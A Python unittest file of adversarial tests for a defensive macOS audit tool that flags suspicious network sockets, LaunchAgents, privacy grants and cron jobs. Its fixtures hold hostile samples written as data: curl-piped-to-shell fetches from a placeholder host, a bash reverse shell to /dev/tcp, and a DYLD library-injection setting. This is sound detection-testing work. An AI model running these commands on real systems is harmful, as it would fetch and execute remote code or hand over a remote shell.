"""Adversarial / red-team regression tests (stdlib unittest; also pytest-compatible)."""
import io
import json
import os
import plistlib
import sqlite3
import subprocess
import sys
import tempfile
import unittest
from contextlib import redirect_stderr, redirect_stdout
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from mac_watchdog import cli, core


def _write_plist(home: Path, name: str, data: object) -> Path:
    d = home / "LaunchAgents"
    d.mkdir(parents=True, exist_ok=True)
    p = d / name
    p.write_bytes(plistlib.dumps(data))
    return p


class TestSubprocessAndCoverage(unittest.TestCase):
    def test_failed_probes_report_incomplete_not_clean(self):
        def boom(cmd, **kwargs):
            raise FileNotFoundError(cmd[0])

        with mock.patch.object(core.subprocess, "run", side_effect=boom):
            with mock.patch.object(core, "launch_items_with_status", return_value=([], {})):
                with mock.patch.object(core, "tcc_grants_with_status", return_value=([], {})):
                    report = core.audit()
        self.assertEqual(report["coverage"]["lsof"]["status"], "unavailable")
        self.assertEqual(report["coverage"]["ps"]["status"], "unavailable")
        self.assertEqual(report["coverage"]["crontab"]["status"], "unavailable")
        md = core.markdown(report)
        self.assertIn("INCOMPLETE", md)
        self.assertIn("NOT CHECKED", md)
        self.assertNotIn("No findings from enabled checks", md)

    def test_absolute_path_allowlist_and_lsof_before_ps_and_safe_env(self):
        calls = []

        def fake_run(cmd, **kwargs):
            calls.append((list(cmd), kwargs))
            return types_proc(stdout="", stderr="", returncode=0)

        with mock.patch.object(core.subprocess, "run", side_effect=fake_run):
            with mock.patch.object(core, "launch_items_with_status", return_value=([], {})):
                with mock.patch.object(core, "tcc_grants_with_status", return_value=([], {})):
                    core.audit()

        self.assertEqual(
            [c[0][0] for c in calls],
            [core.LSOF_BIN, core.PS_BIN, core.CRONTAB_BIN],
        )
        self.assertIn("+c", calls[0][0])
        self.assertEqual(calls[2][0], [core.CRONTAB_BIN, "-l"])
        for _, kw in calls:
            self.assertEqual(kw.get("stdin"), subprocess.DEVNULL)
            self.assertEqual(kw.get("errors"), "replace")
            self.assertEqual(kw.get("env"), core.SAFE_ENV)
            self.assertFalse(kw.get("shell", False))

    def test_run_status_invalid_utf8_preserved_with_replacement(self):
        status, out, _ = core.run_status(["/usr/bin/printf", r"123 /bin/ok\n456 /bin/\377bad\n"])
        self.assertEqual(status, "ok")
        self.assertIn("123 /bin/ok", out)
        self.assertIn("456 /bin/\ufffdbad", out)

    def test_run_status_timeout_and_legitimate_empty_exits(self):
        status, out, reason = core.run_status(["/bin/sleep", "5"], timeout=0.1)
        self.assertEqual(status, "timeout")
        self.assertEqual(out, "")
        self.assertIn("timed out", reason)

        with mock.patch.object(
            core.subprocess, "run", return_value=types_proc(stdout="", stderr="", returncode=1)
        ):
            st, _, _ = core.run_status([core.LSOF_BIN], empty_ok_rc=1)
            self.assertEqual(st, "ok")
            st_fail, _, _ = core.run_status([core.CRONTAB_BIN, "-l"], empty_ok_rc=1, empty_ok_stderr_substr="no crontab")
            self.assertEqual(st_fail, "failed")

        with mock.patch.object(
            core.subprocess,
            "run",
            return_value=types_proc(stdout="", stderr="no crontab for hatch\n", returncode=1),
        ):
            st_ok, _, _ = core.run_status([core.CRONTAB_BIN, "-l"], empty_ok_rc=1, empty_ok_stderr_substr="no crontab")
            self.assertEqual(st_ok, "ok")


class TestLsofAndNetwork(unittest.TestCase):
    def test_parse_lsof_unicode_digit_does_not_crash_and_decodes_spaces(self):
        text = (
            "COMMAND PID USER FD TYPE DEVICE SIZE/OFF NODE NAME\n"
            "bad \u00b2 u 3u IPv4 0 0 TCP 1.2.3.4:1 (ESTABLISHED)\n"
            "Google\\x20Chrome 4242 alice 10u IPv4 0 0 TCP 10.0.0.2:5555->1.1.1.1:443 (ESTABLISHED)\n"
        )
        rows = core.parse_lsof(text)
        self.assertEqual(len(rows), 1)
        self.assertEqual(rows[0]["command"], "Google Chrome")
        self.assertEqual(rows[0]["pid"], 4242)

    def test_path_normalization_catches_bypasses_and_avoids_project_tmp_fp(self):
        malicious_paths = [
            "/System/../tmp/evil",
            "/TMP/evil",
            "//tmp//evil",
            "/private/tmp/evil",
            "/private/var/folders/ab/cd/T/evil",
            "/usr/libexec/../../tmp/evil",
            "/USERS/SHARED/evil",
        ]
        for idx, p in enumerate(malicious_paths, 1):
            findings = core.network_findings(
                [{"command": "worker", "pid": idx, "user": "u", "name": "1.2.3.4:443"}],
                {idx: p},
            )
            self.assertTrue(findings and findings[0].severity == "high", f"missed {p}")

        benign = core.network_findings(
            [{"command": "node", "pid": 9, "user": "u", "name": "1.2.3.4:443"}],
            {9: "/Users/u/code/tmp/node"},
        )
        self.assertEqual(benign, [])

    def test_name_only_not_high_and_traversal_cannot_spoof_apple(self):
        f_app = core.network_findings(
            [{"command": "macupdate", "pid": 1, "user": "u", "name": "1.2.3.4:443"}],
            {1: "/Applications/Foo.app/Contents/MacOS/MacUpdater"},
        )
        self.assertEqual(len(f_app), 1)
        self.assertEqual(f_app[0].severity, "medium")

        f_trav = core.network_findings(
            [{"command": "updaterd", "pid": 2, "user": "u", "name": "1.2.3.4:443"}],
            {2: "/System/../Users/u/updaterd"},
        )
        self.assertEqual(len(f_trav), 1)
        self.assertEqual(f_trav[0].severity, "medium")

    def test_connections_grouped_per_process(self):
        rows = [
            {"command": "evil", "pid": 77, "user": "u", "name": f"10.0.0.1:{5000+i}->203.0.113.7:443"}
            for i in range(20)
        ]
        findings = core.network_findings(rows, {77: "/private/tmp/evil"})
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].severity, "high")
        self.assertIn("20 unique", findings[0].evidence)

    def test_shell_holding_tcp_socket_flagged_medium(self):
        findings = core.network_findings(
            [{"command": "bash", "pid": 99, "user": "u", "name": "10.0.0.2:50000->203.0.113.9:4444 (ESTABLISHED)"}],
            {99: "/bin/bash"},
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].severity, "medium")


class TestLaunchItemsAndPersistence(unittest.TestCase):
    def test_home_scans_launch_agents_once(self):
        with tempfile.TemporaryDirectory() as d:
            home = Path(d)
            _write_plist(home, "a.plist", {"Label": "a", "ProgramArguments": ["/opt/a"]})
            items = core.launch_items(home=home)
            self.assertEqual(len(items), 1)

    def test_hostile_plists_never_crash_and_json_serialize(self):
        cases = [
            ("str_args.plist", {"Label": "a", "ProgramArguments": "/tmp/evil"}),
            ("dict_args.plist", {"Label": "b", "ProgramArguments": {"x": 1}}),
            ("int_arg.plist", {"Label": "c", "ProgramArguments": ["/tmp/evil", 123]}),
            ("int_prog.plist", {"Label": "d", "Program": 123}),
            ("bytes_label.plist", {"Label": b"\x00\xff", "ProgramArguments": ["/opt/x"]}),
            ("bytes_arg.plist", {"Label": "f", "ProgramArguments": [b"/tmp/e"]}),
            ("list_root.plist", ["not", "a", "dict"]),
        ]
        with tempfile.TemporaryDirectory() as d:
            home = Path(d)
            for name, obj in cases:
                _write_plist(home, name, obj)
            items = core.launch_items(home=home)
            self.assertEqual(len(items), len(cases))
            findings = core.persistence_findings(items)
            # int_arg.plist carries /tmp/evil AND invalid int 123: must NOT downgrade HIGH to MEDIUM
            highs = [f for f in findings if f.severity == "high"]
            self.assertTrue(any("c" in f.title or "/tmp/evil" in f.evidence for f in highs))
            json.dumps({"launch_items": items, "findings": [f.dict() for f in findings]})

    def test_fifo_and_oversized_and_deep_plist_do_not_hang(self):
        with tempfile.TemporaryDirectory() as d:
            home = Path(d)
            la = home / "LaunchAgents"
            la.mkdir()
            os.mkfifo(la / "fifo.plist")
            (la / "huge.plist").write_bytes(b"A" * (core.MAX_PLIST_BYTES + 16))
            deep = b"<?xml version='1.0'?><plist version='1.0'>" + b"<array>" * 1200 + b"</array>" * 1200 + b"</plist>"
            (la / "deep.plist").write_bytes(deep)
            items, cov = core.launch_items_with_status(home=home)
            self.assertEqual(len(items), 3)
            errors = {Path(i["path"]).name: i["error"] for i in items}
            self.assertEqual(errors["fifo.plist"], "non_regular_file")
            self.assertEqual(errors["huge.plist"], "too_large")
            self.assertEqual(errors["deep.plist"], "invalid_plist")
            self.assertEqual(next(iter(cov.values()))["status"], "partial")

    def test_program_wins_and_interpreter_payloads_and_env_inject(self):
        with tempfile.TemporaryDirectory() as d:
            home = Path(d)
            _write_plist(home, "1_prog.plist", {
                "Label": "prog",
                "Program": "/tmp/evil",
                "ProgramArguments": ["/usr/libexec/ok"],
            })
            _write_plist(home, "2_pipe.plist", {
                "Label": "pipe",
                "ProgramArguments": ["/bin/sh", "-c", "curl -s http://x.invalid/p | sh"],
                "RunAtLoad": True,
            })
            _write_plist(home, "3_login_flag.plist", {
                "Label": "lc",
                "ProgramArguments": ["/bin/bash", "-lc", "bash -i >& /dev/tcp/203.0.113.1/4444 0>&1"],
            })
            _write_plist(home, "4_dyld.plist", {
                "Label": "dyld",
                "ProgramArguments": ["/usr/bin/true"],
                "EnvironmentVariables": {"DYLD_INSERT_LIBRARIES": "/opt/libx.dylib", "SECRET_TOKEN": "should-not-appear"},
            })
            _write_plist(home, "5_benign_log.plist", {
                "Label": "log",
                "ProgramArguments": ["/bin/sh", "-c", "/opt/tool/run > /tmp/tool.log 2>&1"],
            })
            _write_plist(home, "6_trav_keepalive.plist", {
                "Label": "trav",
                "ProgramArguments": ["/System/../Users/u/agent"],
                "KeepAlive": True,
            })
            items = core.launch_items(home=home)
            serialized = json.dumps(items)
            self.assertNotIn("should-not-appear", serialized)
            by_title = {f.title: f.severity for f in core.persistence_findings(items)}
            self.assertEqual(by_title["Launch item runs from unusual path: prog"], "high")
            self.assertEqual(by_title["Launch item runs suspicious inline command: pipe"], "high")
            self.assertEqual(by_title["Launch item runs suspicious inline command: lc"], "high")
            self.assertEqual(by_title["Launch item injects loader environment variable: dyld"], "high")
            self.assertFalse(any("log" in t for t in by_title))
            self.assertEqual(by_title["KeepAlive launch item: trav"], "low")


class TestTCC(unittest.TestCase):
    def _make_db(self, path: Path, legacy: bool = False, rows=()):
        con = sqlite3.connect(str(path))
        if legacy:
            con.execute("CREATE TABLE access (service TEXT, client TEXT, allowed INTEGER)")
            con.executemany("INSERT INTO access VALUES (?, ?, ?)", rows)
        else:
            con.execute("CREATE TABLE access (service TEXT, client TEXT, auth_value INTEGER)")
            con.executemany("INSERT INTO access VALUES (?, ?, ?)", rows)
        con.commit()
        con.close()

    def test_tcc_uri_special_chars_and_services_and_legacy(self):
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "TCC?mode=rw#frag%20.db"
            self._make_db(p, rows=[
                ("kTCCServiceListenEvent", "com.evil.logger", 2),
                ("kTCCServiceCamera", "com.denied", 0),
                ("kTCCServiceSystemPolicyAllFiles", "/private/tmp/agent", 2),
                ("kTCCServiceSystemPolicyAllFiles", "com.apple.Terminal", 2),
                ("kTCCServiceScreenCapture", "com.apple.x/../../tmp/fake", 2),
            ])
            grants, cov = core.tcc_grants_with_status([str(p)])
            self.assertEqual(cov[f"tcc:{p}"]["status"], "ok")
            self.assertEqual(len(grants), 4)
            findings = core.tcc_findings(grants)
            sevs = {(f.severity, f.title) for f in findings}
            self.assertIn(("medium", "Input Monitoring granted to com.evil.logger"), sevs)
            self.assertIn(("high", "Full Disk Access granted to unusual path /private/tmp/agent"), sevs)
            self.assertIn(("medium", "Full Disk Access granted to interactive host com.apple.Terminal"), sevs)
            self.assertIn(("medium", "Screen Recording granted to com.apple.x/../../tmp/fake"), sevs)

            leg = Path(d) / "legacy.db"
            self._make_db(leg, legacy=True, rows=[("kTCCServiceMicrophone", "com.old.app", 1)])
            leg_grants, leg_cov = core.tcc_grants_with_status([str(leg)])
            self.assertEqual(leg_cov[f"tcc:{leg}"]["status"], "ok")
            self.assertEqual(leg_grants[0]["service"], "Microphone")

    def test_tcc_corrupt_closes_connection_and_wal_marks_partial(self):
        with tempfile.TemporaryDirectory() as d:
            bad = Path(d) / "bad.db"
            bad.write_bytes(b"not sqlite")
            grants, cov = core.tcc_grants_with_status([str(bad)])
            self.assertEqual(grants, [])
            self.assertEqual(cov[f"tcc:{bad}"]["status"], "failed")

            good = Path(d) / "TCC.db"
            self._make_db(good, rows=[])
            (Path(d) / "TCC.db-wal").write_bytes(b"walbytes")
            _, wal_cov = core.tcc_grants_with_status([str(good)])
            self.assertEqual(wal_cov[f"tcc:{good}"]["status"], "partial")

            # Verify sqlite connection is closed even when execute() raises
            fake_con = mock.MagicMock()
            fake_con.execute.side_effect = sqlite3.OperationalError("database is locked")
            with mock.patch.object(core.sqlite3, "connect", return_value=fake_con):
                _, err_cov = core.tcc_grants_with_status([str(good)])
            self.assertEqual(err_cov[f"tcc:{good}"]["status"], "failed")
            fake_con.close.assert_called_once()


class TestCronDiffMarkdownCLI(unittest.TestCase):
    def test_cron_filters_noise_and_flags_payload(self):
        sample = (
            "# comment\n"
            "  # indented comment\n"
            "MAILTO=root\n"
            "PATH=/usr/bin:/bin\n"
            "\n"
            "0 3 * * * /opt/backup/run.sh\n"
            "@reboot curl -s http://x.invalid/a | bash\n"
        )
        with mock.patch.object(core, "run_status", return_value=("ok", sample, "")):
            entries = core.cron_entries()
        self.assertEqual(len(entries), 2)
        findings = core.cron_findings(entries)
        self.assertEqual(findings[0].severity, "high")
        self.assertEqual(findings[1].severity, "low")

    def test_diff_detects_args_sha_removed_cron_and_skips_failed_probes(self):
        old = {
            "launch_items": [{"label": "x", "program": "/bin/sh", "args": ["/bin/sh", "-c", "true"], "plist_sha256": "aaa"}],
            "tcc_grants": [{"service": "Camera", "client": "com.old"}],
            "cron": [],
        }
        new = {
            "launch_items": [{"label": "x", "program": "/bin/sh", "args": ["/bin/sh", "-c", "evil"], "plist_sha256": "bbb"}],
            "tcc_grants": [],
            "cron": ["* * * * * /tmp/x"],
        }
        d = core.diff_baseline(old, new)
        self.assertTrue(d["new_launch_items"])
        self.assertTrue(d["removed_launch_items"])
        self.assertEqual(d["changed_launch_items"], [("x", "/bin/sh")])
        self.assertEqual(d["removed_tcc_grants"], [("Camera", "com.old")])
        self.assertEqual(d["new_cron"], ["* * * * * /tmp/x"])

        with self.assertRaises(ValueError):
            core.diff_baseline([], new)

        old_ok = {"tcc_grants": [{"service": "Camera", "client": "com.a"}], "coverage": {"tcc:/x": {"status": "ok"}}}
        new_fail = {"tcc_grants": [], "coverage": {"tcc:/x": {"status": "unreadable"}}}
        d_skip = core.diff_baseline(old_ok, new_fail)
        self.assertEqual(d_skip["removed_tcc_grants"], [])
        self.assertIn("tcc", d_skip["skipped_diff_probes"])

    def test_baseline_id_handles_non_json_types(self):
        bid = core.baseline_id({"launch_items": [{"label": b"raw"}], "tcc_grants": [], "cron": []})
        self.assertEqual(len(bid), 16)

    def test_markdown_escapes_control_bidi_backtick_and_hides_empty_diff(self):
        report = {
            "baseline_id": "b",
            "diff": {"new_launch_items": [], "new_tcc_grants": []},
            "findings": [{
                "severity": "high",
                "category": "persistence",
                "title": "ok\x1b[2K\u202e\n- **INFO** forged",
                "evidence": "a`b",
                "advice": "check",
            }],
        }
        md = core.markdown(report)
        self.assertNotIn("Diff vs baseline:", md)
        self.assertNotIn("\x1b", md)
        self.assertNotIn("\u202e", md)
        self.assertNotIn("\n- **INFO** forged", md)
        self.assertNotIn("a`b", md)

    def test_cli_baseline_validation_and_exit_codes(self):
        with tempfile.TemporaryDirectory() as d:
            missing = Path(d) / "missing.json"
            bad_json = Path(d) / "bad.json"
            bad_json.write_text("[1, 2, 3]")
            bad_utf8 = Path(d) / "bad_utf8.json"
            bad_utf8.write_bytes(b"\xff\xfe")
            for bad in (missing, bad_json, bad_utf8):
                err = io.StringIO()
                with mock.patch.object(cli, "audit") as m_audit:
                    with redirect_stderr(err):
                        rc = cli.main(["--baseline", str(bad)])
                self.assertEqual(rc, 3)
                m_audit.assert_not_called()

            # High finding -> exit 1 (does not collide with argparse exit 2)
            out = io.StringIO()
            with mock.patch.object(
                cli,
                "audit",
                return_value={"baseline_id": "x", "coverage": {}, "findings": [{"severity": "high", "category": "n", "title": "t", "evidence": "e", "advice": "a"}]},
            ):
                with redirect_stdout(out):
                    self.assertEqual(cli.main([]), 1)

            # Incomplete coverage without high finding -> exit 3
            out = io.StringIO()
            with mock.patch.object(
                cli,
                "audit",
                return_value={"baseline_id": "x", "coverage": {"lsof": {"status": "unavailable", "reason": "missing"}}, "findings": []},
            ):
                with redirect_stdout(out):
                    self.assertEqual(cli.main([]), 3)

            # Clean complete -> exit 0
            out = io.StringIO()
            with mock.patch.object(
                cli,
                "audit",
                return_value={"baseline_id": "x", "coverage": {"lsof": {"status": "ok", "reason": ""}}, "findings": []},
            ):
                with redirect_stdout(out):
                    self.assertEqual(cli.main([]), 0)

            # Baseline diff shown cleanly in markdown
            good_base = Path(d) / "base.json"
            good_base.write_text(json.dumps({"launch_items": [], "tcc_grants": [], "cron": []}))
            out = io.StringIO()
            with mock.patch.object(
                cli,
                "audit",
                return_value={
                    "baseline_id": "x",
                    "coverage": {},
                    "findings": [],
                    "launch_items": [{"label": "NEWITEM", "program": "/opt/new", "args": ["/opt/new"]}],
                    "tcc_grants": [],
                    "cron": [],
                },
            ):
                with redirect_stdout(out):
                    rc = cli.main(["--baseline", str(good_base)])
            self.assertEqual(rc, 0)
            self.assertIn("NEWITEM", out.getvalue())


def types_proc(stdout="", stderr="", returncode=0):
    return subprocess.CompletedProcess(args=[], returncode=returncode, stdout=stdout, stderr=stderr)


if __name__ == "__main__":
    unittest.main()
